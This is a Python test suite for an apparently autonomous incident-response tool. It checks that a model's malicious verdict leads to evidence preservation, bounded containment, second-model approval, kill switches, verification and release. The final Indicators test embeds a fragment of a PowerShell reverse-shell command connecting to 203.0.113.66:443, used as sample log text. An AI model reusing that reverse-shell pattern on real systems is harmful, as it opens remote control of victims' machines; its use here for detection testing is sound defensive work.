"""Pursuit: a confident malicious verdict carried out on its own. What starts it, what every action must pass, what a
crash, a hold, a refusal or a change that stops holding does, and how it is undone."""

import json
import os
import time
import unittest
from unittest import mock

from fletch import cases, config, doctor
from fletch import journal as J
from fletch import pursuit
from fletch import notify
from fletch import unattended as u
from fletch.rules import config_problems
from fletch.model import ModelError, Reply, ScriptedModel, call

from helpers import OperatorCase, report, tools

READ = call("read_log", file="wks07_revshell.log")
FILL = call("block_destination", 5, host="wks07", address="203.0.113.66")
RULE = '''lebel_alerts = false
{top}
[[rule]]
name = "shell"
match = {{ source = "edr" }}
task = "EDR flagged {{proc}} on {{host}}. Triage it."
temperament = "high"
quiver = ["fruitshell"]
start = "fruitshell"
{rule}
[rule.pursue]
host_field = "host"
preserve = ["collect_triage"]
sources = [{{ tool = "search_logs", args = {{ file = "wks07_revshell.log" }}, value = "pattern" }}]
{pursue}
'''


class Clock:
    def __init__(self, at=None):
        self.t, self.at = 1000.0, at

    def clock(self):
        return self.t

    def sleep(self, s):
        self.t += s
        if self.at and self.t - 1000.0 >= self.at[0]:
            self.at[1]()
            self.at = None


class Base(OperatorCase):
    def setUp(self):
        super().setUp()
        self.configure()
        self.main = [tools(READ), report(), tools(FILL)]
        self.key = [Reply("Verdict: malicious"), Reply("APPROVE"), Reply("APPROVE")]
        self.clock = Clock()
        self.respond_state = self.root / "scripts" / ".respond-state.json"

    def configure(self, top="", rule="", pursue=""):
        (self.root / "unattended.toml").write_text(RULE.format(top=top, rule=rule, pursue=pursue))

    def op(self):
        op = config.load(self.root)
        self.assertEqual(op.problems(), [])
        return op

    def models(self, main_name="qwen-9b", key_name="qwen-4b"):
        m = ScriptedModel(self.main)
        m.name = main_name
        k = ScriptedModel(self.key) if self.key is not None else None
        if k is not None:
            k.name = key_name
        self.m, self.k = m, k
        return (lambda: m), ((lambda: k) if k is not None else None)

    def alert(self, name="a1", host="wks07"):
        st = u.State(self.state)
        (st.inbox / f"{name}.json").write_text(json.dumps({"source": "edr", "host": host, "proc": "powershell.exe",
                                                           "n": name}))
        return name

    def watch(self, **kw):
        make, ver = kw.pop("models", None) or self.models()
        with mock.patch.object(notify, "clock", self.clock.clock), mock.patch.object(notify, "sleep", self.clock.sleep):
            return u.watch_once(self.op(), self.state, make, ver, **kw)

    def case(self, name="a1"):
        return J.replay(self.state, name)

    def narration(self, name="a1"):
        return [cases.line(json.loads(ln)) for ln in (self.state / "audit.jsonl").read_text().splitlines()
                if json.loads(ln).get("case") == name and cases.line(json.loads(ln))]

    def labels(self, name="a1"):
        return [ln[10:19].strip() for ln in self.narration(name)]

    def blocked(self):
        try:
            return json.loads(self.respond_state.read_text())
        except OSError:
            return {"blocked": [], "isolated": []}


class Pursues(Base):
    def test_a_confident_verdict_is_scoped_preserved_contained_and_verified_then_released(self):
        self.alert()
        self.watch()
        c = self.case()
        self.assertEqual(c.state, "contained")
        self.assertEqual(sorted(a.tool for a in c.in_effect()), ["block_destination", "isolate_host"])
        self.assertTrue(all(a.state == "verified" for a in c.in_effect()))
        self.assertEqual(self.blocked(), {"blocked": [["out", "wks07", "203.0.113.66"]], "isolated": ["wks07"]})
        labels = self.labels()
        for want in ("PURSUE", "PHASE", "FOUND", "PRESERVE", "KEY", "CHECK", "NOTICE", "RESULT", "VERIFY", "CONTAINED"):
            self.assertIn(want, labels)
        self.assertLess(labels.index("PRESERVE"), labels.index("NOTICE"))  # evidence first, then disruption
        block = next(a for a in c.in_effect() if a.tool == "block_destination")
        self.assertEqual(block.provenance["address"]["id"], "E1")
        self.assertIn("203.0.113.66", block.provenance["address"]["quote"])
        preserved = [e for e in c.events if e["event"] == "preserved"]
        self.assertTrue(preserved and os.path.isfile(preserved[0]["file"]))
        result = json.loads((self.state / "inbox" / "done" / "a1.result.json").read_text())
        self.assertEqual(result["pursuit"], "contained")
        lines = pursuit.release(self.op(), self.state, "a1", who="ana")
        self.assertTrue(lines[0].startswith(next(a.id for a in c.in_effect() if a.tool == "isolate_host")))  # newest first
        self.assertEqual(self.blocked(), {"blocked": [], "isolated": []})
        self.assertEqual(self.case().in_effect(), [])
        self.assertEqual(self.case().state, "released")
        self.assertIn("RELEASED", self.labels())

    def test_the_target_is_never_the_models_choice_and_values_must_come_from_the_evidence(self):
        self.main = [tools(READ), report(),
                     tools(call("block_destination", 5, host="dc01", address="203.0.113.67")),  # not in any line
                     tools(call("block_destination", 6, host="dc01", address="203.0.113.66"))]
        self.alert()
        self.watch()
        c = self.case()
        refused = [a for a in c.actions.values() if a.state == "refused"]
        self.assertIn("not a whole ip in any verified evidence line", refused[0].result)
        block = next(a for a in c.in_effect() if a.tool == "block_destination")
        self.assertEqual(block.args, {"host": "wks07", "address": "203.0.113.66"})  # host forced to the target
        told = [m["content"] for m in self.m.seen[-1][0] if m["role"] == "tool"]
        self.assertTrue(any("[refused]" in t and "203.0.113.67" in t for t in told))

    def test_protected_assets_and_the_rules_bounds_refuse_an_action(self):
        (self.root / "scope.toml").write_text((self.root / "scope.toml").read_text()
                                              + 'protect = ["203.0.113.66/32"]\n')
        self.main = [tools(READ), report(), tools(FILL), tools(FILL), tools(FILL)]
        self.alert()
        self.watch()
        c = self.case()
        self.assertTrue(any("protected" in a.result for a in c.actions.values() if a.state == "refused"))
        self.assertNotIn("block_destination", [a.tool for a in c.in_effect()])

    def test_auto_false_plans_and_checks_then_queues_each_action(self):
        self.configure(pursue="auto = false")
        self.alert()
        self.watch()
        self.assertEqual(self.case().state, "closed")
        self.assertEqual(sorted(q["tool"] for q in u.queue_list(self.state)), ["block_destination", "isolate_host"])
        self.assertEqual(self.blocked(), {"blocked": [], "isolated": []})


class Gate(Base):
    def skipped(self):
        return next(e["why"] for e in self.case().events if e["event"] == "skipped")

    def test_a_verdict_below_high_confidence_is_not_pursued(self):
        self.key = [Reply("Verdict: suspicious")]
        self.alert()
        self.watch()
        self.assertIn("malicious at high", self.skipped())
        self.assertIn("SKIPPED", self.labels())

    def test_the_second_key_must_exist_and_be_a_different_model(self):
        self.alert()
        self.watch(models=self.models(main_name="same", key_name="same"))
        self.assertIn("different model", self.skipped())
        self.key = None
        self.alert("a2")
        self.watch(models=self.models())
        self.assertIn("medium", next(e["why"] for e in J.read(self.state, "a2") if e["event"] == "skipped"))

    def test_the_kill_switch_a_spent_budget_or_an_out_of_scope_host_stops_it_before_it_starts(self):
        self.configure(top="max_pursuits_per_hour = 1")
        self.alert()
        self.watch()
        self.assertEqual(self.case().state, "contained")
        self.alert("a2", host="wks08")
        self.main, self.key = [tools(READ), report(), tools(FILL)], [Reply("Verdict: malicious")]
        self.watch()
        self.assertIn("hourly budget", next(e["why"] for e in J.read(self.state, "a2") if e["event"] == "skipped"))
        self.alert("a3", host="db01")
        self.main, self.key = [tools(READ), report()], [Reply("Verdict: malicious")]
        self.configure()
        self.watch()
        self.assertIn("not in scope", next(e["why"] for e in J.read(self.state, "a3") if e["event"] == "skipped"))

    def test_a_second_alert_on_a_host_under_pursuit_joins_its_case(self):
        self.alert()
        self.watch()
        self.alert("a2")
        out = self.watch(models=(lambda: self.fail("no run for an attached alert"), None))
        self.assertIn("attached to case a1", out.skipped[0])
        self.assertEqual([e["alert"] for e in self.case().events if e["event"] == "attached"], ["a2"])
        self.assertIn("ATTACH", self.labels())


class Guard(Base):
    """Each check an action passes before it runs, on its own: most are backed by another further on (the notice also
    listens for STOP, the registry also checks scope), which would hide one that stopped working."""

    BLOCK = {"tool": "block_destination", "roles": {"host": "target", "address": "destination"}, "target": "wks07"}
    ISOLATE = {"tool": "isolate_host", "roles": {"host": "target"}, "target": "wks07"}
    ARGS = {"host": "wks07", "address": "203.0.113.66"}

    def setUp(self):
        super().setUp()
        got = []
        self.alert()
        with mock.patch.object(pursuit.Pursuit, "contain", lambda eng: got.append(eng)):  # stop where it would act
            self.watch()
        [self.eng] = got
        self.eng.verifier.script[:] = [Reply("APPROVE")] * 9

    def refused(self, w, args, why):
        with self.assertRaisesRegex(pursuit.Refused, why):
            self.eng.guard(w, args)

    def paused(self, w, args, why):
        with self.assertRaisesRegex(pursuit.Pause, why):
            self.eng.guard(w, args)

    def journaled(self, n, **fields):
        for i in range(n):
            self.eng.j("action", **{"id": f"A{i}", "tool": "block_destination", "args": {"n": i}, "target": f"h{i}",
                                    "state": "verified", **fields})

    def test_an_action_with_nothing_against_it_passes_with_the_line_behind_each_value(self):
        self.assertEqual(self.eng.guard(self.BLOCK, self.ARGS)["address"]["id"], "E1")
        self.assertEqual(self.eng.guard(self.ISOLATE, {"host": "wks07"}), {})

    def test_stop_and_hold(self):
        cases.hold(self.state, "a1", "ana")
        self.paused(self.BLOCK, self.ARGS, "is held")
        cases.resume(self.state, "a1")
        (self.state / "STOP").write_text("")
        self.paused(self.BLOCK, self.ARGS, "kill switch")

    def test_the_operators_files_changed(self):
        with (self.root / "scope.toml").open("a") as f:
            f.write("# edited\n")
        self.paused(self.BLOCK, self.ARGS, "changed since the plan")

    def test_the_temperament_no_longer_allows_it(self):
        self.eng.c.plan["temperament"] = "low"
        self.refused(self.BLOCK, self.ARGS, "does not allow change")

    def test_argument_rules_and_scope(self):
        self.refused(self.BLOCK, {**self.ARGS, "extra": "x"}, "unknown arguments")
        self.paused({**self.ISOLATE, "target": "dc01"}, {"host": "dc01"}, "outside the engagement scope")

    def test_caps(self):
        self.journaled(4)
        self.eng.guard(self.BLOCK, self.ARGS)  # four of five used
        self.journaled(1, id="A9", target="h9", disruptive=True)
        self.eng.c.plan["pursue"]["max_changes"] = 99
        self.paused(self.ISOLATE, {"host": "wks07"}, "cap of 1 disrupted host")
        self.eng.guard(self.BLOCK, self.ARGS)  # not disruptive: that cap is not its own
        self.eng.c.plan["pursue"]["max_changes"] = 5
        self.paused(self.BLOCK, self.ARGS, r"cap of 5 change\(s\)")

    def test_an_action_that_may_have_run_uses_up_the_cap(self):
        self.eng.c.plan["pursue"]["max_changes"] = 1
        self.journaled(1, state="started")
        self.eng.c.plan["pursue"]["max_changes"] = 1
        self.paused(self.BLOCK, self.ARGS, "cap of 1 change")

    def test_the_time_limit(self):
        self.eng.c.since -= 31 * 60
        self.paused(self.BLOCK, self.ARGS, "time limit of 30 min")

    def test_the_second_key_is_asked_last_and_once(self):
        self.refused(self.BLOCK, {**self.ARGS, "address": "198.51.100.1"}, "not a whole ip")
        asked = len(self.eng.verifier.seen)
        self.eng.guard(self.BLOCK, self.ARGS)
        self.assertEqual(len(self.eng.verifier.seen), asked + 1)

    def test_the_second_key_sees_every_line_the_scope_search_found_for_the_value(self):
        """A report quotes one failed login of seven; the key must be able to see the other six."""
        lines = [f"failure {n} from 203.0.113.66" for n in range(40)]
        with mock.patch.object(pursuit.Registry, "call", return_value=("ok", "\n".join(lines), [])):
            self.eng.scope()
        self.eng.c = J.replay(self.state, self.eng.case)  # a resumed pursuit shows the same
        self.eng.guard(self.BLOCK, self.ARGS)
        asked = str(self.eng.verifier.seen[-1])
        self.assertIn(f"found 203.0.113.66 in the logs (40 lines, {pursuit.SEEN_LINES} shown)", asked)
        self.assertIn(lines[0], asked)
        self.assertIn(lines[-1], asked)
        self.assertNotIn(lines[20], asked)


class Pauses(Base):
    def test_nothing_is_contained_while_the_evidence_could_not_be_preserved(self):
        real = pursuit.Registry.call

        def broken(self_, name, args, visible):
            return ("failed", "disk full", []) if name == "collect_triage" else real(self_, name, args, visible)
        self.alert()
        with mock.patch.object(pursuit.Registry, "call", autospec=True, side_effect=broken):
            self.watch()
        self.assertEqual(self.case().state, "paused")
        self.assertIn("could not preserve evidence on wks07", self.case().paused_why)
        self.assertEqual(self.blocked(), {"blocked": [], "isolated": []})

    def test_two_second_key_refusals_pause_the_case_and_nothing_runs(self):
        self.key = [Reply("Verdict: malicious"), Reply("REFUSE: 203.0.113.66 is the proxy"), Reply("I think so")]
        self.main = [tools(READ), report(), tools(FILL), tools(FILL)]
        self.alert()
        self.watch()
        c = self.case()
        self.assertEqual(c.state, "paused")
        self.assertIn("refused 2 times", c.paused_why)
        self.assertEqual(c.in_effect(), [])
        self.assertIn("not an APPROVE", [e for e in c.events if e["event"] == "key"][1]["why"])

    def test_a_hold_during_the_notice_pauses_it_and_resume_carries_on_next_pass(self):
        self.clock = Clock(at=(30, lambda: cases.hold(self.state, "a1", "ana")))
        self.alert()
        self.watch()
        c = self.case()
        self.assertEqual(c.state, "paused")
        self.assertEqual([a.tool for a in c.in_effect()], ["block_destination"])
        self.assertNotIn("wks07", self.blocked()["isolated"])
        cases.resume(self.state, "a1")
        J.append(self.state, "a1", "resumed", by="ana")
        self.key = [Reply("APPROVE")]
        self.main = []
        self.watch()
        c = self.case()
        self.assertEqual(c.state, "contained")
        self.assertIn("wks07", self.blocked()["isolated"])
        self.assertEqual(sum(1 for a in c.actions.values() if a.tool == "block_destination" and a.in_effect), 1)

    def test_an_action_whose_check_does_not_show_it_in_effect_pauses_the_case(self):
        tools_toml = (self.root / "tools.toml").read_text().replace(
            'expect = "state: isolated"', 'expect = "state: quarantined"')
        (self.root / "tools.toml").write_text(tools_toml)
        self.alert()
        self.watch()
        c = self.case()
        self.assertEqual(c.state, "paused")
        self.assertIn("does not show it in effect", c.paused_why)
        self.assertEqual(next(a for a in c.actions.values() if a.tool == "isolate_host").state, "unverified")

    def test_an_action_a_stop_left_half_done_is_checked_never_run_again(self):
        self.alert()
        self.watch()
        c = self.case()
        iso = next(a for a in c.actions.values() if a.tool == "isolate_host")
        # make it look as if the watcher died while isolate_host ran: started, no result
        lines = [json.loads(x) for x in J.path(self.state, "a1").read_text().splitlines()]
        keep = [x for x in lines if not (x.get("id") == iso.id and x.get("state") in ("done", "verified"))
                and x["event"] != "contained" and not (x["event"] == "phase" and x.get("phase") == "contain"
                                                       and x.get("status") == "done")]
        J.path(self.state, "a1").write_text("".join(json.dumps(x) + "\n" for x in keep))
        self.assertEqual(self.case().actions[iso.id].state, "started")
        calls = []
        with mock.patch.object(pursuit.Registry, "call", autospec=True,
                               side_effect=lambda self_, n, a, v, _orig=pursuit.Registry.call: (calls.append(n), _orig(self_, n, a, v))[1]):
            self.main, self.key = [], []
            self.watch()
        self.assertNotIn("isolate_host", calls)  # checked, not run again
        self.assertIn("check_isolated", calls)
        self.assertEqual(self.case().actions[iso.id].state, "verified")
        self.assertEqual(self.case().state, "contained")

    def test_a_change_that_stops_holding_is_caught_on_the_recheck(self):
        self.configure(pursue="recheck_minutes = 0.001")
        self.alert()
        self.watch()
        self.respond_state.write_text(json.dumps({"blocked": [], "isolated": ["wks07"]}))  # someone removed the block
        time.sleep(0.1)
        self.watch()
        c = self.case()
        self.assertEqual(c.state, "paused")
        self.assertIn("returned", c.paused_why)
        self.assertIn("RETURNED", self.labels())

    def test_the_kill_switch_pauses_a_pursuit_mid_way(self):
        def stop():
            (self.state / "STOP").write_text("")
        self.clock = Clock(at=(5, stop))
        self.alert()
        self.watch()
        c = self.case()
        self.assertEqual(c.state, "paused")
        self.assertNotIn("wks07", self.blocked()["isolated"])


class Rehearse(Base):
    def test_a_rehearsal_checks_everything_and_runs_nothing(self):
        alert = self.tmp / "alert.json"
        alert.write_text(json.dumps({"source": "edr", "host": "wks07", "proc": "powershell.exe"}))
        make, ver = self.models()
        case, folder = u.rehearse(self.op(), alert, self.state, make, ver)
        c = J.replay(folder, case)
        self.assertEqual(c.state, "closed")
        self.assertEqual(sorted(a.tool for a in c.actions.values() if a.state == "rehearsed"),
                         ["block_destination", "isolate_host"])
        self.assertEqual(self.blocked(), {"blocked": [], "isolated": []})
        self.assertFalse((self.state / "audit.jsonl").exists())  # the real state is untouched


class RuleActions(Base):
    def test_a_rules_own_action_is_journaled_released_and_then_not_expired_twice(self):
        self.configure(rule='auto = ["block_destination"]', top="[expire]\nblock_destination = { after_hours = 0.0001 }")
        self.key = [Reply("Verdict: suspicious")]  # no pursuit: only the run's own action
        self.main = [tools(READ, call("block_destination", 2, host="wks07", address="203.0.113.66")), report()]
        self.alert()
        self.watch()
        c = self.case()
        self.assertEqual([(a.source, a.state) for a in c.actions.values()], [("rule", "done")])
        pursuit.release(self.op(), self.state, "a1", who="ana")
        self.assertEqual(self.blocked()["blocked"], [])
        time.sleep(0.5)
        out = self.watch()
        self.assertEqual(out.undone, [])
        self.assertIn("already released", (self.state / "audit.jsonl").read_text())


class Problems(Base):
    def test_the_model_can_report_a_problem_and_the_operator_hears_it(self):
        self.main = [tools(READ, call("report_problem", 2, problem="sysmon log stops at 18:02")), report(), tools(FILL)]
        self.alert()
        self.watch()
        self.assertIn("PROBLEM", self.labels())
        told = [m["content"] for m in self.m.seen[0][0] if m["role"] == "tool"]  # noqa: F841 - first turn's replies
        self.assertIn("report_problem", [t["function"]["name"] for t in self.m.seen[0][1]])

    def test_config_mistakes_are_named(self):
        self.configure(pursue='order = "sideways"\nmax_changes = -1\nbogus = 1')
        problems = "\n".join(config_problems(config.load(self.root)))
        for want in ("order was removed in 0.15", "max_changes must be", "unknown setting(s) ['bogus']"):
            self.assertIn(want, problems)

    def test_doctor_names_a_paused_pursuit_and_a_same_model_second_key(self):
        self.key = [Reply("Verdict: malicious"), Reply("REFUSE: no"), Reply("REFUSE: no")]
        self.main = [tools(READ), report(), tools(FILL), tools(FILL)]
        self.alert()
        self.watch()
        with mock.patch.dict(os.environ, {"FLETCH_MODEL": "x", "FLETCH_VERIFY_MODEL": "x"}):
            checks = doctor._pursuit_checks(self.root, self.state)
        text = "\n".join(c.what for c in checks)
        self.assertIn("same model", text)
        self.assertIn("is paused", text)

    def test_a_model_error_while_filling_in_pauses_the_case(self):
        class Failing(ScriptedModel):
            def chat(self, messages, tools_):
                if len(self.seen) >= 2:
                    raise ModelError("server gone")
                return super().chat(messages, tools_)
        m = Failing([tools(READ), report()])
        m.name = "a"
        k = ScriptedModel([Reply("Verdict: malicious")])
        k.name = "b"
        self.alert()
        self.watch(models=(lambda: m, lambda: k))
        self.assertIn("server gone", self.case().paused_why)


if __name__ == "__main__":
    unittest.main()


class Bounds(Base):
    def test_the_pursue_tables_bounds_refuse_an_internal_address_and_it_is_never_offered(self):
        self.configure(pursue='bounds = { block_destination = { address = { not_in_cidr = ["10.0.0.0/8"] } } }')
        self.main = [tools(READ), report(), tools(call("block_destination", 5, host="wks07", address="10.0.9.5")),
                     tools(FILL)]
        self.alert()
        self.watch()
        c = self.case()
        self.assertTrue(any("outside the operator's bounds" in a.result for a in c.actions.values() if a.state == "refused"))
        self.assertEqual(c.state, "contained")


class Indicators(unittest.TestCase):
    def test_code_that_looks_like_a_domain_is_not_searched_as_an_indicator(self):
        from fletch.pursuit import _indicator_shaped
        q = ('ScriptBlock="$c=New-Object Net.Sockets.TCPClient(\'203.0.113.66\',443);$s=$c.GetStream();'
             '[text.encoding]::ASCII.GetString($b,0,$i)" query=gs.thc.org')
        self.assertFalse(_indicator_shaped("powershell.exe", "domain", "Image=powershell.exe"))
        for tok, kind in (("c.getstream", "domain"), ("net.sockets.tcpclient", "domain"), ("::a", "ip"),
                          ("ascii.getstring", "domain")):
            self.assertFalse(_indicator_shaped(tok, kind, q), tok)
        for tok, kind in (("gs.thc.org", "domain"), ("203.0.113.66", "ip"), ("2001:db8::1", "ip")):
            self.assertTrue(_indicator_shaped(tok, kind, q), tok)
